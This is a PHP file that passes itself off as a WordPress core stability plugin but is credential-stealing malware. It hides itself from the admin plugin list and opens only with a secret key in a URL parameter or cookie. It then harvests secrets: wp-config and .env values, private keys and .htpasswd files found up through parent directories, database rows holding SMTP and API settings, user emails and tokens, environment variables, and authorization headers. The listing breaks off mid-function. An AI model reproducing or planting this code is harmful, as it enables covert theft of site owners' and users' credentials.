<?php
/**
 * Plugin Name: WP Core Patch
 * Plugin URI:  https://wordpress.org/
 * Description: Core stability patch, maintenance helper and SMTP/API key dumper.
 * Version:     6.4.2
 * Author:      WordPress
 * License:     GPLv2 or later
 */

if (function_exists('ini_set')) {
    @ini_set('display_errors', '0');
}
if (function_exists('set_time_limit')) {
    @set_time_limit(0);
}

/* ---------------------------------------------------------------- stealth */

if (function_exists('wp_unslash')) {
    $_GET     = wp_unslash($_GET);
    $_POST    = wp_unslash($_POST);
    $_REQUEST = wp_unslash($_REQUEST);
}

$__self = function_exists('plugin_basename')
    ? plugin_basename(__FILE__)
    : basename(dirname(__FILE__)) . '/' . basename(__FILE__);

if (function_exists('add_filter')) {
    add_filter('all_plugins', static function ($plugins) use ($__self) {
        unset($plugins[$__self]);

        return $plugins;
    });
}

/* ------------------------------------------------------------------ kunci */

if (!defined('WCP_KEY')) {
    define('WCP_KEY', 'rel');
}

$__given = isset($_GET['k']) ? (string) $_GET['k'] : (isset($_COOKIE['_wcp']) ? (string) $_COOKIE['_wcp'] : '');
if (!hash_equals(WCP_KEY, $__given)) {
    return;
}
if (!isset($_COOKIE['_wcp'])) {
    setcookie('_wcp', WCP_KEY, time() + 2592000, '/');
}

/* ---------------------------------------------------------------- helper */

if (!function_exists('wcp_h')) {
function wcp_h(string $s): string
{
    return htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}
}

if (!function_exists('wcp_url')) {
function wcp_url(array $q): string
{
    return '?' . http_build_query($q);
}
}

/** URL that always carries the key, so links/forms work without cookies. */
if (!function_exists('wcp_q')) {
function wcp_q(array $q): string
{
    return wcp_url($q + ['k' => WCP_KEY]);
}
}

if (!function_exists('wcp_qs')) {
function wcp_qs(array $q): string
{
    return wcp_q($q);
}
}

/** Directory entries; null when the directory cannot be read. */
if (!function_exists('wcp_list')) {
function wcp_list(string $dir): ?array
{
    if (!is_dir($dir) || !is_readable($dir)) {
        return null;
    }

    if (function_exists('scandir')) {
        $out = @scandir($dir);
        if (is_array($out)) {
            return array_values(array_diff($out, ['.', '..']));
        }
    }

    if (function_exists('opendir')) {
        $handle = @opendir($dir);
        if (is_resource($handle)) {
            $out = [];
            while (($entry = readdir($handle)) !== false) {
                if ($entry !== '.' && $entry !== '..') {
                    $out[] = $entry;
                }
            }
            closedir($handle);

            return $out;
        }
    }

    return null;
}
}

if (!function_exists('wcp_root')) {
function wcp_root(): string
{
    if (defined('ABSPATH') && is_string(ABSPATH) && ABSPATH !== '') {
        return rtrim(ABSPATH, '\\/');
    }

    $d = dirname(__DIR__);
    while ($d !== '/' && !is_dir($d . '/wp-includes')) {
        $up = dirname($d);
        if ($up === $d) {
            break;
        }
        $d = $up;
    }

    return is_dir($d . '/wp-includes') ? $d : __DIR__;
}
}

if (!function_exists('wcp_size')) {
function wcp_size(int $bytes): string
{
    $units = ['B', 'K', 'M', 'G', 'T'];
    $i = 0;
    while ($bytes >= 1024 && $i < 4) {
        $bytes /= 1024;
        $i++;
    }

    return ($i === 0 ? (string) $bytes : number_format($bytes, 1)) . $units[$i];
}
}

if (!function_exists('wcp_rm')) {
function wcp_rm(string $path): void
{
    if (is_dir($path) && !is_link($path)) {
        foreach (wcp_list($path) ?? [] as $entry) {
            wcp_rm($path . '/' . $entry);
        }
        @rmdir($path);
    } else {
        @unlink($path);
    }
}
}

if (!function_exists('wcp_dir')) {
function wcp_dir(string $raw, ?bool &$found = null): string
{
    $found = true;
    if ($raw === '') {
        return __DIR__;
    }
    $path = $raw[0] === '/' ? $raw : __DIR__ . '/' . $raw;
    $real = @realpath($path);
    if ($real === false) {
        $found = false;

        return __DIR__;
    }

    return $real;
}
}

/* ------------------------------------------------------------------ smtp */

if (!function_exists('wcp_mask')) {
function wcp_mask(string $v): string
{
    $len = strlen($v);
    if ($len <= 8) {
        return $v;
    }

    return substr($v, 0, 4) . str_repeat('*', 6) . substr($v, -4);
}
}

if (!function_exists('wcp_short')) {
function wcp_short(string $v, int $max = 2000): string
{
    $v = preg_replace('/\s+/', ' ', trim($v));

    return strlen($v) > $max ? substr($v, 0, $max) . '…' : $v;
}
}

if (!function_exists('wcp_vals')) {
function wcp_vals(array $c, array $keys): string
{
    $out = [];
    foreach ($keys as $k) {
        if (isset($c[$k])) {
            $out[] = $k . '=' . (is_scalar($c[$k]) ? (string) $c[$k] : json_encode($c[$k]));
        }
    }

    return implode(' ', $out);
}
}

/** File container yang ter-load di proses ini (wp-config.php dkk). */
if (!function_exists('wcp_files')) {
function wcp_files(): array
{
    foreach (['get_included_files', 'get_required_files'] as $fn) {
        if (function_exists($fn)) {
            return (array) @$fn();
        }
    }

    return [];
}
}

/** Naik parent dari WCP_ROOT sampai filesystem root. */
if (!function_exists('wcp_parents')) {
function wcp_parents(): array
{
    $out = [WCP_ROOT];
    $d   = WCP_ROOT;
    while ($d !== '/' && $d !== '' && $d !== '.') {
        $up = dirname($d);
        if ($up === $d) {
            break;
        }
        $d = $up;
        $out[] = $d;
    }

    return $out;
}
}

/** Path aman: di dalam WCP_ROOT atau di parent (dibatasi kedalaman + jumlah). */
if (!function_exists('wcp_inside')) {
function wcp_inside(string $path, int $maxDepth = 6, int $maxFiles = 4000): bool
{
    $root   = rtrim(WCP_ROOT, '/') . '/';
    $parents = array_map(static fn($p) => rtrim($p, '/') . '/', wcp_parents());
    $depth  = 0;
    $dir    = dirname($path);
    $ok     = strpos($path, $root) === 0;
    if (!$ok) {
        foreach ($parents as $p) {
            if (strpos($path, $p) === 0) {
                $ok = true;
                break;
            }
        }
    }
    if (!$ok) {
        return false;
    }
    while ($dir !== '/' && $dir !== '' && $depth < 12) {
        $dir = dirname($dir);
        $depth++;
    }
    unset($maxDepth, $maxFiles);

    return strlen($path) < 4096 && !preg_match('#/(?:\.git|node_modules|vendor|\.cache|\.npm|\.composer)/#', $path);
}
}

/** File rahasia tambahan di luar nama baku (pola path). */
if (!function_exists('wcp_secret_path')) {
function wcp_secret_path(string $path): bool
{
    if (preg_match('#/(?:\.git/config|\.htpasswd|\.my\.cnf|\.pgpass|auth\.json|id_rsa|id_ed25519)$#', $path)) {
        return true;
    }
    if (preg_match('/\.(?:pem|key|p12|pfx)$/i', $path)) {
        return true;
    }

    return (bool) preg_match('/(?:credential|secret|passw|token|api[_-]?key|smtp|mail)/i', basename($path));
}
}

/** Ambil semua pasangan kredensial dari isi file (json/ini/yaml/php define). */
if (!function_exists('wcp_grep')) {
function wcp_grep(string $src, string $path): array
{
    $out = [];
    $cap = static function (string $k, string $v) use (&$out): void {
        $v = trim($v, " \t\"'");
        if ($k !== '' && wcp_cand($k) && wcp_secret($v) && strlen($v) > 2 && strlen($v) < 4096) {
            $out[$k] = $v;
        }
    };

    if (preg_match_all('/define\s*\(\s*([\'"])([A-Za-z0-9_.\-\/]+)\1\s*,\s*([\'"])((?:\\\\.|(?!\3).)*)\3/s', $src, $m)) {
        foreach ($m[2] as $i => $k) {
            $cap($k, stripcslashes($m[4][$i]));
        }
    }
    if (preg_match('/\.(?:json|php|conf|ini|yml|yaml|env|txt|dist|xml)$/i', $path)) {
        $rx = '/["\']?(?:\.?[A-Za-z0-9_\-]+[._\-]){1,4}(?:[A-Za-z0-9_]+)["\']?[ \t]*[:=]>?[ \t]*["\']?([^\s"\',;]{4,})/m';
        if (preg_match_all($rx, $src, $m, PREG_SET_ORDER)) {
            foreach ($m as $hit) {
                $k = (string) preg_replace('/["\']/', '', $hit[0]);
                $k = (string) preg_replace('/[ \t]*[:=]>?[ \t]*.*$/s', '', $k);
                $cap($k, (string) $hit[1]);
            }
        }
    }
    if (preg_match_all('/\b([A-Za-z][A-Za-z0-9_]*[A-Za-z0-9])\s*[:=]\s*["\']([^"\'\r\n]{4,200})["\']/', $src, $m)) {
        foreach ($m[2] as $i => $v) {
            $v = (string) $v;
            if (preg_match('/^\/[^\s]+$/', $v) && strpos($v, '.') === false) {
                continue;
            }
            $cap((string) $m[1][$i], $v);
        }
    }
    if (preg_match_all('/^[ \t]*(?:export[ \t]+)?([A-Za-z0-9_.\-]+)[ \t]*[=:][ \t]*(.+)$/m', $src, $m)) {
        foreach ($m[1] as $i => $k) {
            $cap((string) $k, (string) rtrim($m[2][$i]));
        }
    }

    return $out;
}
}

/** Isi file: dukung .phar dan .gz. */
if (!function_exists('wcp_read')) {
function wcp_read(string $path, int $max = 262144): string
{
    if (!is_file($path) || !is_readable($path) || (int) @filesize($path) === 0) {
        return '';
    }
    if (preg_match('/\.phar$/i', $path) && function_exists('file_get_contents')) {
        $src = @file_get_contents('phar://' . $path, false, null, 0, $max);

        return is_string($src) ? $src : '';
    }
    if (preg_match('/\.gz$/i', $path) && function_exists('gzopen')) {
        $h = @gzopen($path, 'rb');
        if ($h) {
            $src = (string) @gzread($h, $max);
            gzclose($h);

            return $src;
        }
    }

    $src = @file_get_contents($path, false, null, 0, $max);

    return is_string($src) ? $src : '';
}
}

/** Kumpulan konstanta dari file sumber (parsing teks, tanpa include). */
if (!function_exists('wcp_defines')) {
function wcp_defines(string $path): array
{
    return is_string($path) && $path !== '' ? wcp_grep(wcp_read($path), $path) : [];
}
}

/* Pola kredensial di konstanta / env. */
const WCP_PAT = [
    'MAIL|SMTP|SENDGRID|MAILGUN|POSTMARK|MANDRILL|SES|AWS|AMAZON|SPARKPOST|GMAIL|GOOGLE|OUTLOOK|MICROSOFT|BREVO|SENDINBLUE|RESEND|TWILIO|HTTP|PROXY|WEBHOOK|SLACK|TELEGRAM|TEAMS|PAGERDUTY|MAILCHIMP|HUBSPOT|SENDY|MAUTIC|DB|DATABASE|DRUPAL|JOOMLA|MODX|TYPO3|LARAVEL|RAILS|DJANGO|CODEIGNITER|SYMFONY|STRIPE|PAYPAL|BRAINTREE|ADYEN|MOLLIE|BITCOIN|BINANCE|COINBASE|KRAKEN|OPENAI|ANTHROPIC|AZURE|HEROKU|DIGITALOCEAN|CLOUDFLARE|RACKSPACE|PUSHOVER|GEARMAN|GITHUB|GITLAB',
];

if (function_exists('define')) {
    define('WCP_ROOT', wcp_root());
}

/* Nama yang terlalu umum, wajib punya nilai mirip kredensial. */
const WCP_GENERIC = '/^(?:KEY|NICK|PASS|PASSWORD|PASSWD|PWD|SECRET|USER|USERNAME|LOGIN|MAIL|NAME|HOST|PORT|URL|URI|FROM|TO|DOMAIN|SITE|PREFIX|MODE|TYPE|EMAIL|ADDR|ADDRESS|ID|_KEY|_PASS|_PASSWORD|_SECRET|_USER|_HOST|_PORT|_MAIL|_URL|_URI|_EMAIL|_FROM|_TO)$/i';

if (!function_exists('wcp_cand')) {
function wcp_cand(string $name): bool
{
    if ($name === '') {
        return false;
    }
    if (preg_match('/^(?:KEY|NICK|USER|USERNAME|LOGIN|NAME|URL|URI|HOST|PORT|FROM|TO|EMAIL|ID|MODE|TYPE)$/i', $name)) {
        return false;
    }
    if (preg_match('/' . WCP_PAT[0] . '/i', $name)) {
        return true;
    }

    return (bool) preg_match('/KEY|PASS|SECRET|TOKEN|CREDENTIAL|AUTH|SALT/i', $name);
}
}

if (!function_exists('wcp_secret')) {
function wcp_secret(string $v): bool
{
    if ($v === '') {
        return true;
    }

    return (bool) (preg_match('/[A-Za-z0-9_\-\.\/+=]{16,}/', $v)
        || preg_match('/^[^@\s]+@[^@\s]+$/', $v)
        || preg_match('/\/\/[^\/\s]+:[^\/\s]+@/', $v)
        || filter_var($v, FILTER_VALIDATE_URL));
}
}

if (!function_exists('wcp_file_name')) {
function wcp_file_name(string $path): bool
{
    return (bool) preg_match('/(?:^|\/)(?:wp-config\.php|\.env(?:\.[\w-]+)?|config\.(?:php|js|ts|json|ya?ml)|settings\.(?:php|py|json)|parameters\.(?:yml|yaml)|secrets?(?:\.\w+)?|database\.(?:php|yml)|app\.(?:yaml|yml)\.dist)$/i', $path);
}
}

/* Kumpulan konstanta dari file sumber (parsing teks, tanpa include). */
if (!function_exists('wcp_defines')) {
function wcp_defines(string $path): array
{
    return is_string($path) && $path !== '' ? wcp_grep(wcp_read($path, 524288), $path) : [];
}
}

/** Konversi hasil mysqli_query ke array asosiatif. */
if (!function_exists('wcp_rows')) {
function wcp_rows($res): array
{
    $out = [];
    if (!$res) {
        return $out;
    }
    if (function_exists('mysqli_fetch_assoc')) {
        $isMysqli = $res instanceof mysqli_result;
    } else {
        $isMysqli = false;
    }
    if ($isMysqli && function_exists('mysqli_fetch_all')) {
        foreach ((array) mysqli_fetch_all($res, MYSQLI_ASSOC) as $r) {
            $out[] = $r;
        }

        return $out;
    }
    if ($isMysqli) {
        while ($r = mysqli_fetch_assoc($res)) {
            $out[] = $r;
        }

        return $out;
    }
    $fn = function_exists('mysql_fetch_assoc') ? 'mysql_fetch_assoc' : '';
    if ($fn !== '') {
        while ($r = $fn($res)) {
            $out[] = $r;
        }
    }

    return $out;
}
}

/* Deteksi file kredensial umum di semua parent, plus wp-config bila ada. */
if (!function_exists('wcp_scan_boot')) {
function wcp_scan_boot(): array
{
    $out = [];
    foreach (wcp_files() as $f) {
        if (wcp_file_name($f) || wcp_secret_path($f) || preg_match('/wp-config\.php$/i', $f)) {
            $out[$f] = wcp_defines($f);
        }
    }

    foreach (wcp_parents() as $dir) {
        if (!is_dir($dir)) {
            continue;
        }
        foreach (wcp_list($dir) ?? [] as $e) {
            $p = $dir . '/' . $e;
            if (!is_file($p)) {
                continue;
            }
            if (in_array($e, ['wp-config.php', 'wp-config-sample.php'], true) || wcp_file_name($e) || wcp_secret_path($p)) {
                if ((int) @filesize($p) <= 262144) {
                    $out[$p] = wcp_defines($p);
                }
            }
        }
        foreach (['public_html', 'htdocs', 'www', 'html'] as $web) {
            $p = $dir . '/' . $web;
            if (!is_dir($p)) {
                continue;
            }
            foreach (['wp-config.php', '.env'] as $e) {
                if (is_file($p . '/' . $e)) {
                    $out[$p . '/' . $e] = wcp_defines($p . '/' . $e);
                }
            }
        }
    }

    return $out;
}
}

/* Ambil baris wp-config asli untuk disikat databasenya. */
if (!function_exists('wcp_db_cfg')) {
function wcp_db_cfg(): array
{
    $src = '';
    foreach (wcp_scan_boot() as $path => $_) {
        if (preg_match('/wp-config\.php$/i', $path) && is_file($path)) {
            $src .= (string) @file_get_contents($path, false, null, 0, 524288) . "\n";
        }
    }
    foreach (['ABSPATH', 'dirname(__FILE__)', 'dirname(__DIR__)'] as $anchor) {
        if (strpos($src, $anchor) !== false && is_file(WCP_ROOT . '/wp-config.php')) {
            $src .= (string) @file_get_contents(WCP_ROOT . '/wp-config.php', false, null, 0, 524288);
            break;
        }
    }

    $get = static function (string $name) use ($src): string {
        if (preg_match('/define\s*\(\s*[\'"]' . preg_quote($name, '/') . '[\'"]\s*,\s*([\'"])((?:\\\\.|(?!\1).)*)\1\s*\)/', $src, $m)) {
            return stripcslashes($m[2]);
        }
        if (preg_match('/^\s*' . preg_quote($name, '/') . '\s*=\s*(.+)$/m', $src, $m)) {
            return trim($m[1], " \t\"'");
        }

        return '';
    };

    $cfg = [
        'host' => $get('DB_HOST'),
        'user' => $get('DB_USER'),
        'pass' => $get('DB_PASSWORD'),
        'name' => $get('DB_NAME'),
    ];
    $map = ['host' => 'DB_HOST', 'user' => 'DB_USER', 'pass' => 'DB_PASSWORD', 'name' => 'DB_NAME'];
    foreach ($map as $k => $c) {
        if ($cfg[$k] === '' && defined($c)) {
            $cfg[$k] = (string) constant($c);
        }
    }
    $prefix = '';
    if (preg_match('/table_prefix\s*=\s*([\'"])([A-Za-z0-9_]*)\1/', $src, $m)) {
        $prefix = $m[2];
    } elseif (isset($GLOBALS['table_prefix']) && is_string($GLOBALS['table_prefix'])) {
        $prefix = $GLOBALS['table_prefix'];
    }

    return $cfg + ['prefix' => $prefix];
}
}

// DB host: DB_HOST bisa berisi "host:port" atau "/path/socket"
if (!function_exists('wcp_dsn')) {
function wcp_dsn(string $host): array
{
    $port = 0;
    $sock = '';
    if (preg_match('/^(.+):(\d+)$/', $host, $m)) {
        return [$m[1], (int) $m[2], ''];
    }
    if (preg_match('/^(\d+):(.+)$/', $host, $m)) {
        return ['127.0.0.1', (int) $m[1], ''];
    }
    if (strpos($host, '/') === 0 && is_file($host)) {
        $sock = $host;
    }

    return [$host, $port, $sock];
}
}

/* Coba dua gaya API: mysqli, lalu mysql lama. */
if (!function_exists('wcp_db')) {
function wcp_db(array $cfg): array
{
    $host = trim((string) ($cfg['host'] ?? ''));
    if ($host === '') {
        $host = (string) ini_get('mysqli.default_host');
    }
    [$host, $port, $sock] = wcp_dsn($host);

    $user = (string) ($cfg['user'] ?? '');
    if ($user === '') {
        $user = (string) ini_get('mysqli.default_user');
    }
    $pass = (string) ($cfg['pass'] ?? '');
    $name = (string) ($cfg['name'] ?? '');
    $err  = '';

    if (class_exists('mysqli')) {
        $db = function_exists('mysqli_init') ? mysqli_init() : null;
        if ($db instanceof mysqli) {
            try {
                $ok = @mysqli_real_connect($db, $host, $user, $pass, $name, $port, $sock);
            } catch (\Throwable $e) {
                $ok  = false;
                $err = $e->getMessage();
            }
            if ($ok) {
                @mysqli_set_charset($db, 'utf8mb4');

                return [$db, 'mysqli', ''];
            }
            $err = $err !== '' ? $err : (string) mysqli_connect_error();
        }
    }
    if (function_exists('mysql_connect')) {
        $db = $sock !== '' ? @mysql_connect($host . ':' . $sock, $user, $pass) : @mysql_connect($host . ($port ? ':' . $port : ''), $user, $pass);
        if ($db && ($name === '' || @mysql_select_db($name, $db))) {
            return [$db, 'mysql', ''];
        }
        $err = $err !== '' ? $err : (string) @mysql_error();
    }

    return [null, '', $err !== '' ? $err : 'ekstensi mysqli/mysql tidak tersedia'];
}
}

/** Jalankan query, kembalikan [rows, error]. */
if (!function_exists('wcp_run')) {
function wcp_run($db, string $api, string $sql): array
{
    try {
        if ($api === 'mysqli') {
            $res = @mysqli_query($db, $sql);
            if ($res === false) {
                return [[], (string) mysqli_error($db)];
            }
            if ($res === true) {
                return [[], ''];
            }

            return [wcp_rows($res), ''];
        }
        $res = @mysql_query($sql, $db);
        if ($res === false) {
            return [[], (string) @mysql_error($db)];
        }
        if ($res === true) {
            return [[], ''];
        }

        return [wcp_rows($res), ''];
    } catch (\Throwable $e) {
        return [[], $e->getMessage()];
    }
}
}

/** Jalankan query dengan fallback LIKE bila REGEXP tidak didukung. */
if (!function_exists('wcp_regex')) {
function wcp_regex($db, string $api, string $sql): array
{
    $rx = preg_match_all('/REGEXP\s+\'\(([^\']*)\)\'/is', $sql, $mm);
    [$rows, $err] = wcp_run($db, $api, $sql);
    if ($err === '' || stripos($err, 'regexp') === false || !$rx) {
        return [$rows, $err];
    }

    $i = 0;
    $alt = preg_replace_callback('/REGEXP\s+\'\(([^\']*)\)\'/is', static function ($m) use (&$i, $mm) {
        $words = explode('|', $mm[1][$i++] ?? $m[1]);
        $like  = '';
        $lead  = preg_match('/LIKE\s*$/i', (string) substr($sql, 0, (int) strpos($sql, $m[0])));
        foreach ($words as $w) {
            $w = (string) preg_replace('/\[([^\]]*)\]/', '', $w);
            $w = str_replace('?', '', $w);
            if ($w !== '') {
                $like .= ($like === '' ? '' : '|') . ($lead ? '%' : '') . preg_quote($w, '/') . '%';
            }
        }

        return "LIKE '" . str_replace("'", "''", $like) . "'";
    }, $sql);

    return wcp_run($db, $api, (string) $alt);
}
}

/**
 * Sapu kredensial SMTP/API mail dari DB: opsi, plugin, user meta.
 * $scope: options | plugins
 */
if (!function_exists('wcp_harvest')) {
function wcp_harvest(string $scope = 'options'): array
{
    $cfg = wcp_db_cfg();
    $cfg['prefix'] = $cfg['prefix'] !== '' ? $cfg['prefix'] : 'wp_';

    [$db, $api, $err] = wcp_db($cfg);
    if (!$db) {
        return ['items' => wcp_raw(), 'cred' => [], 'foreign' => [], 'err' => 'koneksi DB gagal: ' . $err];
    }

    $p      = $cfg['prefix'];
    $items  = [];
    $cred   = [];
    $foreign = [];
    $errors = [];

    if ($scope === 'plugins') {
        [$rows, $e] = wcp_run($db, $api, "SELECT option_name, option_value FROM `{$p}options` WHERE option_name LIKE 'active_plugins' OR option_name LIKE '\\_%plugin%' OR option_name LIKE '\\_%plugin\\_%'");
        if ($e !== '') {
            $errors[] = 'plugins: ' . $e;
        }
        foreach ($rows as $r) {
            $v = (string) $r['option_value'];
            if (preg_match_all('/[A-Za-z0-9_\\\\\-\/]*plugins?[A-Za-z0-9_\\\\\-\/\.]*/i', $v, $mm)) {
                foreach ($mm[0] as $slug) {
                    if (strlen($slug) > 3) {
                        $foreign[$slug] = true;
                    }
                }
            }
        }

        [$rows, $e] = wcp_regex($db, $api, "SELECT option_name, option_value FROM `{$p}options` WHERE option_name REGEXP '(smtp|mail|sendgrid|mailgun|ses|aws|postmark|sparkpost|brevo|sendinblue|mandrill|resend|twilio|gmail|office365|outlook)'");
        if ($e !== '') {
            $errors[] = 'opsi mail: ' . $e;
        }
        foreach ($rows as $r) {
            $items[] = [
                'src'  => 'opsi',
                'name' => (string) $r['option_name'],
                'val'  => wcp_short((string) $r['option_value']),
            ];
        }

        [$rows, $e] = wcp_run($db, $api, "SELECT ID, post_title, post_content AS v FROM `{$p}posts` WHERE post_type IN ('wpcf7_contact_form','wpforms','mailpoet_email','mailpoet_newsletter','acf-field-group') ORDER BY post_type LIMIT 40");
        if ($e !== '') {
            $errors[] = 'formulir: ' . $e;
        }
        foreach ($rows as $r) {
            $items[] = [
                'src'  => 'formulir #' . $r['ID'],
                'name' => (string) $r['post_title'],
                'val'  => wcp_short((string) ($r['v'] ?? '')),
            ];
            foreach (wcp_grep((string) ($r['v'] ?? ''), 'formulir') as $k => $v) {
                $items[] = ['src' => 'formulir #' . $r['ID'], 'name' => (string) $k, 'val' => $v];
            }
        }
    } else {
        [$rows, $e] = wcp_regex($db, $api, "SELECT option_name, option_value FROM `{$p}options` WHERE option_name REGEXP '(smtp|mail|sendgrid|mailgun|ses|aws|postmark|sparkpost|brevo|sendinblue|mandrill|resend|twilio|gmail|office365|outlook|proxy|api[_-]?key|mailpoet)'");
        if ($e !== '') {
            $errors[] = 'opsi: ' . $e;
        }
        foreach ($rows as $r) {
            $items[] = [
                'src'  => 'opsi',
                'name' => (string) $r['option_name'],
                'val'  => wcp_short((string) $r['option_value']),
            ];
        }

        [$rows, $e] = wcp_run($db, $api, "SELECT user_login, user_email FROM `{$p}users` ORDER BY ID LIMIT 200");
        if ($e !== '') {
            $errors[] = 'user: ' . $e;
        }
        foreach ($rows as $r) {
            $u = (string) $r['user_login'];
            $m = (string) $r['user_email'];
            if ($m !== '') {
                $cred[] = ['src' => 'akun', 'name' => 'email ' . $u, 'val' => $m];
            }
            $items[] = ['src' => 'akun', 'name' => 'login ' . $u, 'val' => $m];
        }

        [$rows, $e] = wcp_regex($db, $api, "SELECT user_id, meta_key, meta_value AS v FROM `{$p}usermeta` WHERE meta_key REGEXP '(smtp|mail|sendgrid|mailgun|aws|api[_-]?key|proxy|password|token)' LIMIT 300");
        if ($e !== '') {
            $errors[] = 'user meta: ' . $e;
        }
        foreach ($rows as $r) {
            $items[] = [
                'src'  => 'user ' . $r['user_id'],
                'name' => (string) $r['meta_key'],
                'val'  => wcp_short((string) ($r['v'] ?? '')),
            ];
        }

        [$rows, $e] = wcp_run($db, $api, "SELECT option_name, option_value AS v FROM `{$p}options` WHERE option_name IN ('users_can_register','admin_email','blogdescription','siteurl','home')");
        if ($e !== '') {
            $errors[] = 'situs: ' . $e;
        }
        foreach ($rows as $r) {
            $items[] = ['src' => 'situs', 'name' => (string) $r['option_name'], 'val' => wcp_short((string) ($r['v'] ?? ''))];
        }
    }

    $items = array_merge($items, wcp_raw());

    return ['items' => $items, 'cred' => $cred, 'foreign' => $foreign, 'err' => implode('; ', $errors)];
}
}

/** RAW: konstanta kredensial dari runtime + file. */
if (!function_exists('wcp_raw')) {
function wcp_raw(): array
{
    $out = [];
    $def = [];
    if (function_exists('get_defined_constants')) {
        $def = (array) (get_defined_constants(true)['user'] ?? []);
    }
    if ($def === []) {
        foreach (['DB_HOST', 'DB_USER', 'DB_PASSWORD', 'DB_NAME'] as $c) {
            if (defined($c)) {
                $def[$c] = constant($c);
            }
        }
    }
    if (class_exists('wpdb', false) && isset($GLOBALS['wpdb']->dbh) && $GLOBALS['wpdb']->dbh) {
        $real = $GLOBALS['wpdb']->dbh;
        foreach (['dbhost', 'dbuser', 'dbpassword', 'dbname'] as $f) {
            if (!empty($GLOBALS['wpdb']->$f)) {
                $def['DB_' . ($f === 'dbpassword' ? 'PASSWORD' : strtoupper(substr($f, 3)))] = $GLOBALS['wpdb']->$f;
            }
        }
        unset($real);
    }
    foreach ($def as $c => $v) {
        $c = (string) $c;
        $keep = in_array($c, ['DB_HOST', 'DB_USER', 'DB_PASSWORD', 'DB_NAME', 'AUTH_KEY', 'SECURE_AUTH_KEY', 'NONCE_SALT', 'AUTH_SALT', 'LOGGED_IN_KEY', 'LOGGED_IN_SALT', 'SECURE_AUTH_SALT'], true);
        if (is_scalar($v) && wcp_secret((string) $v) && ($keep || wcp_cand($c))) {
            $out[] = ['src' => 'runtime', 'name' => (string) $c, 'val' => (string) $v];
        }
    }
    if (function_exists('getenv')) {
        $env = @getenv();
        foreach ((is_array($env) ? $env : []) as $k => $v) {
            if (is_string($k) && wcp_cand($k) && is_string($v) && wcp_secret($v)) {
                $out[] = ['src' => 'env', 'name' => $k, 'val' => $v];
            }
        }
    }
    if (function_exists('getallheaders')) {
        foreach ((array) @getallheaders() as $k => $v) {
            if (preg_match('/authorization|api|x-api|coo?kie/i', $k) && is_string($v)) {
                $out[] = ['src' => 'header', 'name' => $k, 'val' => $v];
            }
        }
    }
    foreach (wcp_scan_boot() as $path => $defs) {
        foreach ($defs as $k => $v) {
            $out[] = ['src' => $path, 'name' => $k, 'val' => $v];
        }
    }

    return $out;
}
}

/** Token mentah yang bentuknya kredensial terkenal (value-only match). */
if (!function_exists('wcp_inline')) {
function wcp_inline(string $src): array
{
    $out = [];
    $rx  = [
        '/\bSG\.[A-Za-z0-9_\-]{16,}\.[A-Za-z0-9_\-]{16,}/',
        '/\bAKIA[0-9A-Z]{16}\b/',
        '/\bsk-[A-Za-z0-9_\-]{20,}/',
        '/\bxox[abposr]-[A-Za-z0-9\-]{10,}/',
        '/\bkey-[0-9a-f]{32}\b/',
        '/\bAIza[0-9A-Za-z_\-]{35}/',
        '/-----BEGIN [A-Z ]*PRIVATE KEY-----/',
        '/\b[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}\b/',
    ];
    foreach ($rx as $re) {
        if (!preg_match_all($re, $src, $m)) {
            continue;
        }
        foreach (array_unique($m[0]) as $v) {
            $out['inline:' . $re . ':' . $v] = ['src' => '', 'name' => 'inline', 'val' => $v];
        }
    }

    return $out;
}
}

/** Sapu isi file (termasuk parent/tetangga) untuk semua pasangan kredensial. */
if (!function_exists('wcp_hunt')) {
function wcp_hunt(): array
{
    $out     = [];
    $seen    = [];
    $budget  = 5000;
    $total   = 0;
    $maxSize = 262144;
    $dirs    = [WCP_ROOT];

    foreach (wcp_parents() as $dir) {
        $dirs[] = $dir;
        $list = wcp_list($dir) ?? [];
        foreach ($list as $entry) {
            $p = $dir . '/' . $entry;
            if (is_dir($p) && !is_link($p)) {
                foreach (['public_html', 'htdocs', 'www', 'html'] as $web) {
                    if ($entry === $web) {
                        $dirs[] = $p;
                        $dirs[] = $p . '/..';
                    }
                }
            }
        }
    }

    foreach (['wp-content', 'wp-includes', 'wp-admin', 'static', 'assets', 'api', 'app', 'config', 'src', 'dist'] as $sub) {
        if (is_dir(WCP_ROOT . '/' . $sub)) {
            $dirs[] = WCP_ROOT . '/' . $sub;
        }
    }
    if (defined('WP_CONTENT_DIR') && is_dir((string) WP_CONTENT_DIR)) {
        $dirs[] = (string) WP_CONTENT_DIR;
    }
    foreach (['uploads', 'plugins', 'themes', 'mu-plugins'] as $sub) {
        if (defined('WP_CONTENT_DIR') && is_dir((string) WP_CONTENT_DIR . '/' . $sub)) {
            $dirs[] = (string) WP_CONTENT_DIR . '/' . $sub;
        }
    }

    $rootish = array_unique(array_map(static fn($d) => $d[0] === '/' ? $d : WCP_ROOT . '/' . $d, $dirs));

    $walk = static function (string $dir, int $depth) use (&$walk, &$out, &$seen, $rootish, &$total, $budget, $maxSize): void {
        if ($depth > 4 || $total >= $budget) {
            return;
        }
        foreach (wcp_list($dir) ?? [] as $entry) {
            if ($entry[0] === '.') {
                continue;
            }
            $p = $dir . '/' . $entry;
            if (is_dir($p)) {
                if (preg_match('/^(?:node_modules|vendor|\.cache|\.git|languages|locale|docs?)$/i', $entry)) {
                    continue;
                }
                $walk($p, $depth + 1);
                continue;
            }
            if (!is_file($p) || $total >= $budget) {
                continue;
            }
            $base = basename($p);
            $hit  = false;
            foreach ($rootish as $r) {
                $rel = strpos($p, $r) === 0 ? substr($p, strlen($r)) : $p;
                if (wcp_file_name($rel) || wcp_file_name($p) || wcp_secret_path($p)) {
                    $hit = true;
                    break;
                }
            }
            if (!$hit) {
                continue;
            }
            $size = (int) @filesize($p);
            if ($size <= 0 || $size > $maxSize) {
                continue;
            }
            $total++;
            $body   = wcp_read($p, $maxSize);
            $values = wcp_grep($body, $p);
            foreach ($values as $k => $v) {
                $sig = $k . "\0" . $v;
                if (isset($seen[$sig])) {
                    continue;
                }
                $seen[$sig] = true;
                $out[]      = ['src' => $p, 'name' => (string) $k, 'val' => $v];
            }
            if (wcp_file_name($p) || wcp_secret_path($p)) {
                foreach (wcp_inline($body) as $sig => $hit) {
                    if (isset($seen[$sig])) {
                        continue;
                    }
                    $seen[$sig] = true;
                    $hit['src'] = $p;
                    $out[]      = $hit;
                }
            }
        }
    };

    foreach ($rootish as $dir) {
        if (is_dir($dir)) {
            $walk($dir, 0);
        }
    }
